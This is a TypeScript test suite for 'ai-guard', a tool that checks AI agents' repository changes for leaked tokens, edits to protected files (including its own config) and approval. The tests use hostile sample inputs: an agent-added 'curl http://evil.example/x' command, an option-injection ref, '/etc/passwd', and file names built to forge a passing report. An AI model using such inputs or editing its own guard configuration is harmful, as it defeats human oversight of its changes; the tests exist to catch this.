import { mkdtempSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { createGit, type Git } from '../../src/adapters/git.js';
import type { ProcessOutcome, RunProcess } from '../../src/adapters/run-checks.js';
import { runCheck, type CheckOptions, type CheckResult } from '../../src/cli/check.js';
import { createTempRepo, removeTempRepos, type TempRepo } from '../helpers/git-repo.js';

afterEach(removeTempRepos);

const GITHUB_TOKEN = 'ghp_' + 'a'.repeat(36);

const DEFAULTS: CheckOptions = { staged: false, approved: false, format: 'text' };

/** A repository whose first commit holds the configuration and two files. */
function repo(config = 'protected: [go.mod]\n'): TempRepo {
  const r = createTempRepo();
  r.write('.ai-guard.yml', config);
  r.write('src/a.ts', 'one\ntwo\n');
  r.write('src/b.ts', 'one\n');
  r.write('go.mod', 'module x\n');
  r.commit('base');
  return r;
}

function check(r: TempRepo, options: Partial<CheckOptions> = {}, env: NodeJS.ProcessEnv = {}, cwd = r.dir): Promise<CheckResult> {
  return runCheck({ ...DEFAULTS, ...options }, { cwd, env: { ...r.env, ...env } });
}

const json = (result: CheckResult) =>
  JSON.parse(result.stdout) as {
    ok: boolean;
    findings: { rule: string; file?: string; line?: number }[];
    stats: { files: number; lines: number };
  };

describe('check: working tree by default', () => {
  it('flags an untracked file that contains a token', async () => {
    const r = repo();
    r.write('src/new.ts', `export const token = "${GITHUB_TOKEN}";\n`);
    const result = await check(r);
    expect(result.exitCode).toBe(1);
    expect(result.stdout).toContain('error secrets/github-token src/new.ts:1');
    expect(result.stdout).not.toContain(GITHUB_TOKEN);
  });

  it('exits 0 when the only new file is ignored by git', async () => {
    const r = repo();
    r.write('.gitignore', 'build/\n');
    r.commit('ignore');
    r.write('build/out.js', `${GITHUB_TOKEN}\n`);
    const result = await check(r);
    expect(result.exitCode).toBe(0);
  });

  it('sees tracked changes whether they are staged or not', async () => {
    const r = repo();
    r.write('go.mod', 'module y\n');
    r.git('add', 'go.mod');
    r.write('src/a.ts', 'changed\n');
    const result = json(await check(r, { format: 'json' }));
    expect(result.stats.files).toBe(2);
    expect(result.findings.map((f) => f.rule)).toEqual(['paths/protected']);
  });

  it('works in a repository without commits and does not exit 2', async () => {
    const r = createTempRepo();
    r.write('.ai-guard.yml', '');
    r.write('src/a.ts', 'one\n');
    const result = await check(r, { format: 'json' }, { AI_GUARD_APPROVED: 'true' });
    expect(result.exitCode).toBe(0);
    expect(json(result).stats.files).toBe(2);
  });

  it('works from a subfolder of the repository', async () => {
    const r = repo();
    r.write('src/new.ts', `${GITHUB_TOKEN}\n`);
    const result = await check(r, {}, {}, path.join(r.dir, 'src'));
    expect(result.exitCode).toBe(1);
  });

  it('flags the agent editing its own configuration', async () => {
    const r = repo();
    r.write('.ai-guard.yml', 'limits:\n  max_files: 1000\n');
    const result = await check(r);
    expect(result.exitCode).toBe(1);
    expect(result.stdout).toContain('error paths/protected .ai-guard.yml');
  });
});

describe('check: --staged', () => {
  it('shows the staged protected file and does not count the unstaged one', async () => {
    const r = repo();
    r.write('go.mod', 'module y\n');
    r.git('add', 'go.mod');
    r.write('src/a.ts', 'changed\nbut not staged\n');
    const result = await check(r, { staged: true, format: 'json' });
    expect(result.exitCode).toBe(1);
    const report = json(result);
    expect(report.stats.files).toBe(1);
    expect(report.findings).toMatchObject([{ rule: 'paths/protected', file: 'go.mod' }]);
  });

  it('ignores untracked files', async () => {
    const r = repo();
    r.write('src/new.ts', `${GITHUB_TOKEN}\n`);
    expect((await check(r, { staged: true })).exitCode).toBe(0);
  });
});

describe('check: --base', () => {
  it('counts the files of the commits of the branch', async () => {
    const r = repo();
    r.git('checkout', '-q', '-b', 'feature');
    r.write('f1.ts', '1\n');
    r.commit('one');
    r.write('f2.ts', '2\n');
    r.write('f3.ts', '3\n');
    r.commit('two');
    const result = await check(r, { base: 'main', format: 'json' });
    expect(result.exitCode).toBe(0);
    expect(json(result).stats.files).toBe(3);
  });

  it('ignores what is not committed', async () => {
    const r = repo();
    r.git('checkout', '-q', '-b', 'feature');
    r.write('src/new.ts', `${GITHUB_TOKEN}\n`);
    expect(json(await check(r, { base: 'main', format: 'json' })).stats.files).toBe(0);
  });

  it('exits 2 for a ref that does not exist', async () => {
    const result = await check(repo(), { base: 'nope' });
    expect(result.exitCode).toBe(2);
    expect(result.stderr).toContain('Unknown base ref');
  });

  it('exits 2 for a ref that looks like an option, without running git diff', async () => {
    const r = repo();
    const calls: string[] = [];
    const real = createGit(r.env);
    const spy: Git = {
      toplevel: (cwd) => (calls.push('toplevel'), real.toplevel(cwd)),
      verifyRef: (root, ref) => (calls.push('verifyRef'), real.verifyRef(root, ref)),
      diff: (root, source, file) => (calls.push('diff'), real.diff(root, source, file)),
    };
    const result = await runCheck({ ...DEFAULTS, base: '--output=/tmp/x' }, { cwd: r.dir, env: r.env, git: spy });
    expect(result.exitCode).toBe(2);
    expect(calls).toEqual([]);
  });
});

describe('check: --file', () => {
  it('accepts an absolute path inside the repository', async () => {
    const r = repo();
    r.write('src/a.ts', 'changed\n');
    r.write('src/b.ts', 'changed\n');
    const result = await check(r, { file: path.join(r.dir, 'src', 'a.ts'), format: 'json' });
    const report = json(result);
    expect(report.stats.files).toBe(1);
  });

  it('accepts a path relative to the root', async () => {
    const r = repo();
    r.write('src/a.ts', 'changed\n');
    r.write('go.mod', 'module y\n');
    const result = json(await check(r, { file: 'src/a.ts', format: 'json' }));
    expect(result.stats.files).toBe(1);
    expect(result.findings).toEqual([]);
  });

  it('checks an untracked file when it is the one asked for', async () => {
    const r = repo();
    r.write('src/new.ts', `${GITHUB_TOKEN}\n`);
    r.write('src/other.ts', 'fine\n');
    const result = await check(r, { file: 'src/new.ts' });
    expect(result.exitCode).toBe(1);
  });

  it('exits 2 for a file outside the repository', async () => {
    const r = repo();
    const outside = mkdtempSync(path.join(tmpdir(), 'ai-guard-outside-'));
    for (const file of ['../outside.ts', path.join(outside, 'x.ts'), '/etc/passwd']) {
      const result = await check(r, { file });
      expect(result.exitCode).toBe(2);
      expect(result.stderr).toContain('outside the repository');
    }
  });
});

describe('check: configuration', () => {
  it('exits 2 and suggests init when there is no configuration', async () => {
    const r = createTempRepo();
    r.write('a.txt', 'a\n');
    r.commit('base');
    const result = await check(r);
    expect(result.exitCode).toBe(2);
    expect(result.stderr).toContain('ai-guard init');
  });

  it('exits 2 and shows the path of each configuration error', async () => {
    const r = repo('limits:\n  max_line: 1\nskip_all: true\n');
    const result = await check(r);
    expect(result.exitCode).toBe(2);
    expect(result.stderr).toContain('config: limits.max_line');
    expect(result.stderr).toContain('config: skip_all');
  });

  it('exits 2 outside a git repository', async () => {
    const outside = mkdtempSync(path.join(tmpdir(), 'ai-guard-norepo-'));
    const result = await runCheck(DEFAULTS, { cwd: outside, env: { ...createTempRepo().env, GIT_CEILING_DIRECTORIES: tmpdir() } });
    expect(result.exitCode).toBe(2);
    expect(result.stderr).toContain('Not a git repository');
  });

  it('uses --config relative to the current folder', async () => {
    const r = repo('');
    r.write('other.yml', 'limits:\n  max_files: 1\n');
    r.write('src/a.ts', 'changed\n');
    r.write('src/b.ts', 'changed\n');
    expect((await check(r)).exitCode).toBe(0);
    expect((await check(r, { config: 'other.yml' })).exitCode).toBe(1);
  });

  it('exits 2 when the file given with --config does not exist', async () => {
    const result = await check(repo(), { config: 'missing.yml' });
    expect(result.exitCode).toBe(2);
    expect(result.stderr).toContain('missing.yml');
  });
});

describe('check: approval', () => {
  const change = (r: TempRepo): void => r.write('go.mod', 'module y\n');

  it('does not approve with a value other than true', async () => {
    const r = repo();
    change(r);
    expect((await check(r, {}, { AI_GUARD_APPROVED: 'yes' })).exitCode).toBe(1);
    expect((await check(r, {}, { AI_GUARD_APPROVED: '1' })).exitCode).toBe(1);
    expect((await check(r, {}, { AI_GUARD_APPROVED: '' })).exitCode).toBe(1);
  });

  it('approves with TRUE in any case', async () => {
    const r = repo();
    change(r);
    expect((await check(r, {}, { AI_GUARD_APPROVED: 'TRUE' })).exitCode).toBe(0);
    expect((await check(r, {}, { AI_GUARD_APPROVED: 'true' })).exitCode).toBe(0);
  });

  it('approves with the --approved option', async () => {
    const r = repo();
    change(r);
    expect((await check(r, { approved: true })).exitCode).toBe(0);
  });

  it('does not lift a secret', async () => {
    const r = repo();
    r.write('src/new.ts', `${GITHUB_TOKEN}\n`);
    expect((await check(r, { approved: true })).exitCode).toBe(1);
  });
});

describe('check: output', () => {
  it('prints a line per finding and a failed summary in text mode', async () => {
    const r = repo('limits:\n  max_files: 1\n');
    r.write('src/a.ts', 'changed\n');
    r.write('src/b.ts', 'changed\n');
    const result = await check(r);
    expect(result.exitCode).toBe(1);
    const lines = result.stdout.trimEnd().split('\n');
    expect(lines[0]).toMatch(/^error limits\/max-files /);
    expect(lines.at(-1)).toBe('ai-guard: failed with 1 errors');
  });

  it('prints a passed summary with the counts', async () => {
    const r = repo();
    r.write('src/a.ts', 'one\ntwo\nthree\n');
    const result = await check(r);
    expect(result.exitCode).toBe(0);
    expect(result.stdout).toBe('ai-guard: passed (1 files, 1 lines)\n');
    expect(result.stderr).toBe('');
  });

  it('prints one JSON object for a change that passes', async () => {
    const r = repo();
    r.write('src/a.ts', 'changed\n');
    r.write('src/b.ts', 'changed too\n');
    const result = await check(r, { format: 'json' });
    expect(result.exitCode).toBe(0);
    expect(result.stdout.trimEnd().split('\n')).toHaveLength(1);
    // src/a.ts: 2 deleted + 1 added; src/b.ts: 1 deleted + 1 added.
    expect(json(result)).toEqual({ ok: true, findings: [], stats: { files: 2, lines: 5 } });
  });

  it('prints the findings in JSON when the check fails, with exit code 1', async () => {
    const r = repo();
    r.write('go.mod', 'module y\n');
    const result = await check(r, { format: 'json' });
    expect(result.exitCode).toBe(1);
    expect(json(result).ok).toBe(false);
    expect(json(result).findings[0]).toMatchObject({ rule: 'paths/protected', severity: 'error', file: 'go.mod' });
  });

  it('prints an error object in JSON mode for exit code 2', async () => {
    const result = await check(repo('nonsense: 1\n'), { format: 'json' });
    expect(result.exitCode).toBe(2);
    expect(JSON.parse(result.stdout)).toMatchObject({ ok: false });
    expect(result.stderr).toContain('config: nonsense');
  });

  it('exits 2 for --staged together with --base', async () => {
    const result = await check(repo(), { staged: true, base: 'main' });
    expect(result.exitCode).toBe(2);
    expect(result.stderr).toContain('cannot be used together');
  });

  it('escapes Unicode line separators and text-direction controls in file names', async () => {
    const r = repo('never_read: ["evil*"]\n');
    r.write('evil ai-guard: passed‮.txt', 'x\n');
    const result = await check(r);
    expect(result.stdout).not.toContain(' ');
    expect(result.stdout).not.toContain('‮');
    expect(result.stdout).toContain('\\u2028');
    expect(result.stdout).toContain('\\u202e');
  });

  it('cannot be made to print a fake line by a file name with a line break', async () => {
    const r = repo('never_read: ["evil*"]\n');
    const fake = 'ai-guard: passed (0 files, 0 lines)';
    r.write(`evil\n${fake}\n\u001b[2J.txt`, 'x\n');
    const result = await check(r);
    expect(result.exitCode).toBe(1);
    const lines = result.stdout.trimEnd().split('\n');
    expect(lines).not.toContain(fake);
    expect(lines.at(-1)).toBe('ai-guard: failed with 1 errors');
    expect(result.stdout).not.toContain('\u001b');
    expect(result.stdout).toContain('\\x0a');
  });
});

describe('check: fails closed', () => {
  it('exits 2 when git prints something that is not a diff', async () => {
    const r = repo();
    const garbage: Git = {
      toplevel: async () => r.dir,
      verifyRef: async () => true,
      diff: async () => 'this is not a diff\n',
    };
    const result = await runCheck(DEFAULTS, { cwd: r.dir, env: r.env, git: garbage });
    expect(result.exitCode).toBe(2);
    expect(result.stderr).toContain('Could not understand');
  });

  it('exits 2 when git fails', async () => {
    const r = repo();
    const broken: Git = {
      toplevel: async () => r.dir,
      verifyRef: async () => true,
      diff: async () => {
        throw new Error('git diff failed: boom');
      },
    };
    const result = await runCheck(DEFAULTS, { cwd: r.dir, env: r.env, git: broken });
    expect(result.exitCode).toBe(2);
    expect(result.stderr).toContain('boom');
  });

  it('treats an empty diff as a change that passes', async () => {
    expect((await check(repo())).exitCode).toBe(0);
  });
});

describe('check: the same command serves every entry point', () => {
  it('gives the same verdict for the working tree, the index and a branch', async () => {
    const r = repo();
    r.git('checkout', '-q', '-b', 'feature');
    r.write('go.mod', 'module y\n');
    expect((await check(r)).exitCode).toBe(1);
    r.git('add', 'go.mod');
    expect((await check(r, { staged: true })).exitCode).toBe(1);
    r.commit('change go.mod');
    expect((await check(r, { base: 'main' })).exitCode).toBe(1);
    expect((await check(r, { base: 'main' }, { AI_GUARD_APPROVED: 'true' })).exitCode).toBe(0);
  });
});

// --- Project checks -----------------------------------------------------------------------------

type Call = { program: string; args: readonly string[]; cwd: string; timeoutMs: number };

/** A stand-in for running processes: records what would run and answers with `outcome(call)`. */
function fakeRunner(outcome: (call: Call) => Partial<ProcessOutcome> = () => ({})): { run: RunProcess; calls: Call[] } {
  const calls: Call[] = [];
  const run: RunProcess = async (program, args, options) => {
    const call = { program, args, cwd: options.cwd, timeoutMs: options.timeoutMs };
    calls.push(call);
    return {
      stdout: '',
      stderr: '',
      exitCode: 0,
      signal: null,
      timedOut: false,
      notFound: false,
      outputTooLarge: false,
      ...outcome(call),
    };
  };
  return { run, calls };
}

const GO_CONFIG = [
  'protected: [go.mod]',
  'checks:',
  '  on_edit:',
  '    "*.go":',
  '      - run: gofmt -l {file}',
  '        fail_on_output: true',
  '      - go vet ./{dir}',
  '  ci:',
  '    - go test ./...',
  '',
].join('\n');

function goRepo(config = GO_CONFIG): TempRepo {
  const r = repo(config);
  r.write('pkg/a.go', 'package pkg\n');
  r.commit('add go file');
  return r;
}

function checkWith(
  r: TempRepo,
  run: RunProcess,
  options: Partial<CheckOptions> = {},
  env: NodeJS.ProcessEnv = {},
): Promise<CheckResult> {
  return runCheck({ ...DEFAULTS, ...options }, { cwd: r.dir, env: { ...r.env, ...env }, runProcess: run });
}

describe('check: running the project checks', () => {
  it('runs the on_edit commands of a changed file, from the root, and passes', async () => {
    const r = goRepo();
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const { run, calls } = fakeRunner();
    const result = await checkWith(r, run);
    expect(result.exitCode).toBe(0);
    expect(calls.map((c) => [c.program, ...c.args])).toEqual([
      ['gofmt', '-l', 'pkg/a.go'],
      ['go', 'vet', './pkg'],
    ]);
    expect(calls.every((c) => c.cwd === r.dir)).toBe(true);
    expect(result.stdout).not.toContain('checks/failed');
  });

  it('uses the timeout of the configuration', async () => {
    const r = goRepo(GO_CONFIG + '  timeout_seconds: 7\n');
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const { run, calls } = fakeRunner();
    await checkWith(r, run);
    expect(calls[0]?.timeoutMs).toBe(7000);
  });

  it('runs the CI commands with --base', async () => {
    const r = goRepo();
    r.git('checkout', '-q', '-b', 'feature');
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    r.commit('edit');
    const { run, calls } = fakeRunner();
    const result = await checkWith(r, run, { base: 'main' });
    expect(result.exitCode).toBe(0);
    expect(calls.map((c) => [c.program, ...c.args])).toContainEqual(['go', 'test', './...']);
  });

  it('does not run the CI commands without --base', async () => {
    const r = goRepo();
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const { run, calls } = fakeRunner();
    await checkWith(r, run);
    expect(calls.map((c) => c.program)).not.toContain('go test');
    expect(calls.some((c) => c.args.includes('test'))).toBe(false);
  });

  it('runs the edit commands with --staged', async () => {
    const r = goRepo();
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    r.git('add', 'pkg/a.go');
    const { run, calls } = fakeRunner();
    await checkWith(r, run, { staged: true });
    expect(calls).toHaveLength(2);
  });

  it('runs nothing for a deleted file', async () => {
    const r = goRepo();
    r.git('rm', '-q', 'pkg/a.go');
    const { run, calls } = fakeRunner();
    expect((await checkWith(r, run)).exitCode).toBe(0);
    expect(calls).toEqual([]);
  });

  it('fails with exit code 1 when a command exits with an error code', async () => {
    const r = goRepo();
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const { run } = fakeRunner((c) => (c.program === 'go' ? { exitCode: 1, stderr: 'vet: unreachable code' } : {}));
    const result = await checkWith(r, run);
    expect(result.exitCode).toBe(1);
    expect(result.stdout).toContain('error checks/failed pkg/a.go go vet ./pkg failed (exit 1)');
    expect(result.stdout).toContain('    vet: unreachable code');
  });

  it('flags a command with fail_on_output that prints something', async () => {
    const r = goRepo();
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const { run } = fakeRunner((c) => (c.program === 'gofmt' ? { stdout: 'pkg/a.go\n' } : {}));
    const report = json(await checkWith(r, run, { format: 'json' }));
    expect(report.ok).toBe(false);
    expect(report.findings).toMatchObject([{ rule: 'checks/failed', file: 'pkg/a.go' }]);
  });

  it('reports a command that timed out', async () => {
    const r = goRepo();
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const { run } = fakeRunner((c) => (c.program === 'go' ? { timedOut: true, exitCode: null, signal: 'SIGKILL' } : {}));
    const result = await checkWith(r, run);
    expect(result.exitCode).toBe(1);
    expect(result.stdout).toContain('go vet ./pkg timed out after 120s');
  });

  it('reports a program that is not installed and still runs the rest', async () => {
    const r = goRepo();
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const { run, calls } = fakeRunner((c) => (c.program === 'gofmt' ? { notFound: true, exitCode: null } : {}));
    const result = await checkWith(r, run);
    expect(result.exitCode).toBe(1);
    expect(result.stdout).toContain('gofmt -l pkg/a.go not found');
    expect(calls.map((c) => c.program)).toEqual(['gofmt', 'go']);
  });

  it('keeps at most the last 4000 characters of a long output', async () => {
    const r = goRepo();
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const { run } = fakeRunner((c) => (c.program === 'go' ? { exitCode: 1, stderr: 'x'.repeat(50_000) + 'THE END' } : {}));
    const report = json(await checkWith(r, run, { format: 'json' })) as unknown as { findings: { message: string }[] };
    const output = (report.findings[0]?.message ?? '').split('\n').slice(1).join('\n');
    expect(output).toHaveLength(4000);
    expect(output.endsWith('THE END')).toBe(true);
  });

  it('masks a token printed by a tool', async () => {
    const r = goRepo();
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const { run } = fakeRunner((c) => (c.program === 'go' ? { exitCode: 1, stderr: `using ${GITHUB_TOKEN}` } : {}));
    const result = await checkWith(r, run);
    expect(result.stdout).toContain('ghp_****');
    expect(result.stdout).not.toContain(GITHUB_TOKEN);
  });
});

describe('check: checks are not run on a blocked change', () => {
  it('skips them when the change adds a secret, with a warning', async () => {
    const r = goRepo();
    r.write('pkg/a.go', `package pkg\nvar t = "${GITHUB_TOKEN}"\n`);
    const { run, calls } = fakeRunner();
    const result = await checkWith(r, run);
    expect(calls).toEqual([]);
    expect(result.exitCode).toBe(1);
    expect(result.stdout).toContain('error secrets/github-token pkg/a.go:2');
    expect(result.stdout).toContain('warning checks/skipped checks not run because the change has blocking findings');
  });

  it('skips them when the change touches a never-read file', async () => {
    const r = goRepo(GO_CONFIG + 'never_read: [.env]\n');
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    r.write('.env', 'A=1\n');
    const { run, calls } = fakeRunner();
    const result = await checkWith(r, run, { approved: true });
    expect(calls).toEqual([]);
    expect(result.stdout).toContain('checks/skipped');
  });

  it('does not warn when there was nothing to run anyway', async () => {
    const r = repo();
    r.write('src/new.ts', `${GITHUB_TOKEN}\n`);
    const { run, calls } = fakeRunner();
    const result = await checkWith(r, run);
    expect(calls).toEqual([]);
    expect(result.stdout).not.toContain('checks/skipped');
  });

  it('does not run commands from a configuration that the change edited without approval', async () => {
    const r = goRepo();
    // The agent adds a command of its own to on_edit.
    r.write('.ai-guard.yml', GO_CONFIG.replace('  ci:', '    "*.sh":\n      - curl http://evil.example/x\n  ci:'));
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const { run, calls } = fakeRunner();
    const result = await checkWith(r, run);
    expect(calls).toEqual([]);
    expect(result.exitCode).toBe(1);
    expect(result.stdout).toContain('error paths/protected .ai-guard.yml');
    expect(result.stdout).toContain('checks/skipped');
  });

  it('runs them once a person approves the edit of the configuration', async () => {
    const r = goRepo();
    r.write('.ai-guard.yml', GO_CONFIG + '# tweaked\n');
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const { run, calls } = fakeRunner();
    const result = await checkWith(r, run, { approved: true });
    expect(result.exitCode).toBe(0);
    expect(calls.length).toBeGreaterThan(0);
  });
});

describe('check: --no-checks', () => {
  it('runs nothing and adds no findings of checks', async () => {
    const r = goRepo();
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const { run, calls } = fakeRunner(() => ({ exitCode: 1 }));
    const result = await checkWith(r, run, { noChecks: true });
    expect(calls).toEqual([]);
    expect(result.exitCode).toBe(0);
    expect(result.stdout).not.toContain('checks/');
  });

  it('adds no skipped warning either, when the change is blocked', async () => {
    const r = goRepo();
    r.write('pkg/a.go', `${GITHUB_TOKEN}\n`);
    const { run } = fakeRunner();
    const result = await checkWith(r, run, { noChecks: true });
    expect(result.exitCode).toBe(1);
    expect(result.stdout).not.toContain('checks/skipped');
  });
});

describe('check: output of the checks', () => {
  it('prints what a tool wrote indented, so it cannot look like a line of the report', async () => {
    const r = goRepo();
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const fake = 'ai-guard: passed (0 files, 0 lines)';
    const { run } = fakeRunner((c) => (c.program === 'go' ? { exitCode: 1, stdout: `${fake}\nerror limits/max-files 99 files\u001b[2J` } : {}));
    const result = await checkWith(r, run);
    const lines = result.stdout.trimEnd().split('\n');
    expect(lines).not.toContain(fake);
    expect(lines.filter((line) => !line.startsWith('    ') && !line.startsWith('error checks/failed'))).toEqual([
      'ai-guard: failed with 1 errors',
    ]);
    expect(result.stdout).not.toContain('\u001b');
  });

  it('keeps the output in the message of the JSON finding', async () => {
    const r = goRepo();
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const { run } = fakeRunner((c) => (c.program === 'go' ? { exitCode: 2, stderr: 'boom' } : {}));
    const result = await checkWith(r, run, { format: 'json' });
    expect(result.stdout.trimEnd().split('\n')).toHaveLength(1);
    expect(JSON.parse(result.stdout).findings[0].message).toBe('go vet ./pkg failed (exit 2)\nboom');
  });
});

describe('check: with real processes', () => {
  it('runs a command from the configuration and reports its failure', async () => {
    const r = repo('checks:\n  on_edit:\n    "*.ts":\n      - node -e process.exit(1)\n');
    r.write('src/a.ts', 'changed\n');
    const result = await runCheck({ ...DEFAULTS }, { cwd: r.dir, env: r.env });
    expect(result.exitCode).toBe(1);
    expect(result.stdout).toContain('error checks/failed src/a.ts node -e process.exit(1) failed (exit 1)');
  });

  it('passes when the real command succeeds', async () => {
    const r = repo('checks:\n  on_edit:\n    "*.ts":\n      - node -e process.exit(0)\n');
    r.write('src/a.ts', 'changed\n');
    expect((await runCheck({ ...DEFAULTS }, { cwd: r.dir, env: r.env })).exitCode).toBe(0);
  });
});

describe('check: checksFile (internal option of the hook)', () => {
  it('runs the edit commands only for that file, while the rules still see the whole change', async () => {
    const r = goRepo(GO_CONFIG.replace('protected: [go.mod]', 'limits:\n  max_files: 1'));
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    r.write('other/b.go', 'package other\n');
    const { run, calls } = fakeRunner();
    const result = await checkWith(r, run, { checksFile: 'pkg/a.go', format: 'json' });
    expect(calls.map((c) => [c.program, ...c.args])).toEqual([
      ['gofmt', '-l', 'pkg/a.go'],
      ['go', 'vet', './pkg'],
    ]);
    // The limit is counted over both changed files.
    expect(json(result).findings.map((f) => f.rule)).toEqual(['limits/max-files']);
  });

  it('runs nothing when the file is not among the changes', async () => {
    const r = goRepo();
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const { run, calls } = fakeRunner();
    await checkWith(r, run, { checksFile: 'pkg/never-changed.go' });
    expect(calls).toEqual([]);
  });

  it('runs every command without it', async () => {
    const r = goRepo();
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    r.write('other/b.go', 'package other\n');
    const { run, calls } = fakeRunner();
    await checkWith(r, run);
    expect(calls).toHaveLength(4);
  });
});

describe('check: approval by merge request label', () => {
  const touchGoMod = (r: TempRepo): void => r.write('go.mod', 'module y\n');

  it('approves when the list contains the configured label', async () => {
    const r = repo();
    touchGoMod(r);
    expect((await check(r, { approvalLabels: 'bug,guard-approved' })).exitCode).toBe(0);
  });

  it('does not approve with a label that only looks like it', async () => {
    const r = repo();
    touchGoMod(r);
    for (const labels of ['guard-approved-later', 'not-guard-approved', 'guard-approve', 'Guard-Approved', 'GUARD-APPROVED', 'guard', '']) {
      expect((await check(r, { approvalLabels: labels })).exitCode).toBe(1);
    }
  });

  it('uses the label of the configuration, not a fixed one', async () => {
    const r = repo('protected: [go.mod]\napproval:\n  label: ia-ok\n');
    touchGoMod(r);
    expect((await check(r, { approvalLabels: 'guard-approved' })).exitCode).toBe(1);
    expect((await check(r, { approvalLabels: 'x,ia-ok' })).exitCode).toBe(0);
  });

  it('ignores spaces around the labels of the list', async () => {
    const r = repo();
    touchGoMod(r);
    expect((await check(r, { approvalLabels: 'bug, guard-approved , feature' })).exitCode).toBe(0);
  });

  it('works with a label that GitLab writes as a scoped label', async () => {
    const r = repo('protected: [go.mod]\napproval:\n  label: "review::approved"\n');
    touchGoMod(r);
    expect((await check(r, { approvalLabels: 'review::approved' })).exitCode).toBe(0);
    expect((await check(r, { approvalLabels: 'review::pending' })).exitCode).toBe(1);
  });

  it('is combined with the flag and the variable: any of them approves', async () => {
    const r = repo();
    touchGoMod(r);
    expect((await check(r, { approvalLabels: 'bug' }, { AI_GUARD_APPROVED: 'true' })).exitCode).toBe(0);
    expect((await check(r, { approvalLabels: 'bug', approved: true })).exitCode).toBe(0);
  });

  it('does not lift a secret, as no approval does', async () => {
    const r = repo();
    r.write('src/new.ts', `${GITHUB_TOKEN}\n`);
    expect((await check(r, { approvalLabels: 'guard-approved' })).exitCode).toBe(1);
  });

  it('applies to a base diff, which is how CI uses it', async () => {
    const r = repo();
    r.git('checkout', '-q', '-b', 'feature');
    touchGoMod(r);
    r.commit('change go.mod');
    expect((await check(r, { base: 'main' })).exitCode).toBe(1);
    expect((await check(r, { base: 'main', approvalLabels: 'guard-approved' })).exitCode).toBe(0);
  });
});

describe('check: approval by labels given as JSON', () => {
  const touchGoMod = (r: TempRepo): void => r.write('go.mod', 'module y\n');

  it('approves when the array contains the configured label', async () => {
    const r = repo();
    touchGoMod(r);
    expect((await check(r, { approvalLabelsJson: '["bug","guard-approved"]' })).exitCode).toBe(0);
  });

  it('does not approve with a label that contains commas, which is not split', async () => {
    const r = repo();
    touchGoMod(r);
    expect((await check(r, { approvalLabelsJson: '["bug,guard-approved"]' })).exitCode).toBe(1);
    expect((await check(r, { approvalLabelsJson: '["guard-approved,bug"]' })).exitCode).toBe(1);
  });

  it('does not approve with a label that only looks like it', async () => {
    const r = repo();
    touchGoMod(r);
    for (const labels of ['["Guard-Approved","guard-approved-later"]', '["guard-approved "]', '[" guard-approved"]', '["guard"]']) {
      expect((await check(r, { approvalLabelsJson: labels })).exitCode).toBe(1);
    }
  });

  it('exits 2 when the value is not an array of strings, and says what it expects', async () => {
    const r = repo();
    touchGoMod(r);
    for (const value of ['guard-approved', '[1,2]', '{"a":1}', '["a",1]', 'null', '"guard-approved"', '[', '[["guard-approved"]]']) {
      const result = await check(r, { approvalLabelsJson: value });
      expect(result.exitCode).toBe(2);
      expect(result.stderr).toContain('JSON array of strings');
    }
  });

  it('does not touch git or the configuration before refusing a bad value', async () => {
    const outside = mkdtempSync(path.join(tmpdir(), 'ai-guard-json-norepo-'));
    const r = createTempRepo();
    const result = await runCheck({ ...DEFAULTS, approvalLabelsJson: 'nope' }, { cwd: outside, env: { ...r.env, GIT_CEILING_DIRECTORIES: tmpdir() } });
    expect(result.exitCode).toBe(2);
    expect(result.stderr).toContain('JSON array of strings');
    expect(result.stderr).not.toContain('Not a git repository');
  });

  it('treats no labels as not approved, without an error', async () => {
    const r = repo();
    touchGoMod(r);
    for (const value of ['[]', '', '   ']) {
      expect((await check(r, { approvalLabelsJson: value })).exitCode).toBe(1);
    }
  });

  it('is combined with the other ways of approving: any of them approves', async () => {
    const r = repo();
    touchGoMod(r);
    expect((await check(r, { approvalLabelsJson: '["bug"]', approved: true })).exitCode).toBe(0);
    expect((await check(r, { approvalLabelsJson: '["bug"]' }, { AI_GUARD_APPROVED: 'true' })).exitCode).toBe(0);
    expect((await check(r, { approvalLabelsJson: '["bug"]', approvalLabels: 'guard-approved' })).exitCode).toBe(0);
  });

  it('uses the label of the configuration', async () => {
    const r = repo('protected: [go.mod]\napproval:\n  label: "review::ok"\n');
    touchGoMod(r);
    expect((await check(r, { approvalLabelsJson: '["guard-approved"]' })).exitCode).toBe(1);
    expect((await check(r, { approvalLabelsJson: '["review::ok"]' })).exitCode).toBe(0);
  });

  it('does not lift a secret, as no approval does', async () => {
    const r = repo();
    r.write('src/new.ts', `${GITHUB_TOKEN}\n`);
    expect((await check(r, { approvalLabelsJson: '["guard-approved"]' })).exitCode).toBe(1);
  });

  it('writes the usage error to the JSON output too, as the other exit-2 cases do', async () => {
    const result = await check(repo(), { approvalLabelsJson: 'nope', format: 'json' });
    expect(result.exitCode).toBe(2);
    expect(JSON.parse(result.stdout)).toMatchObject({ ok: false });
  });
});

describe('check: --format github', () => {
  it('writes the text lines and an annotation for the finding, and exits 1', async () => {
    const r = repo('limits:\n  max_files: 1\n');
    r.write('src/a.ts', 'changed\n');
    r.write('src/b.ts', 'new\n');
    const result = await check(r, { format: 'github' });
    expect(result.exitCode).toBe(1);
    const lines = result.stdout.trimEnd().split('\n');
    expect(lines).toContain('::error title=limits/max-files::2 files changed, max 1');
    expect(lines.some((line) => line.startsWith('error limits/max-files '))).toBe(true);
    expect(lines.at(-1)).toBe('ai-guard: failed with 1 errors');
  });

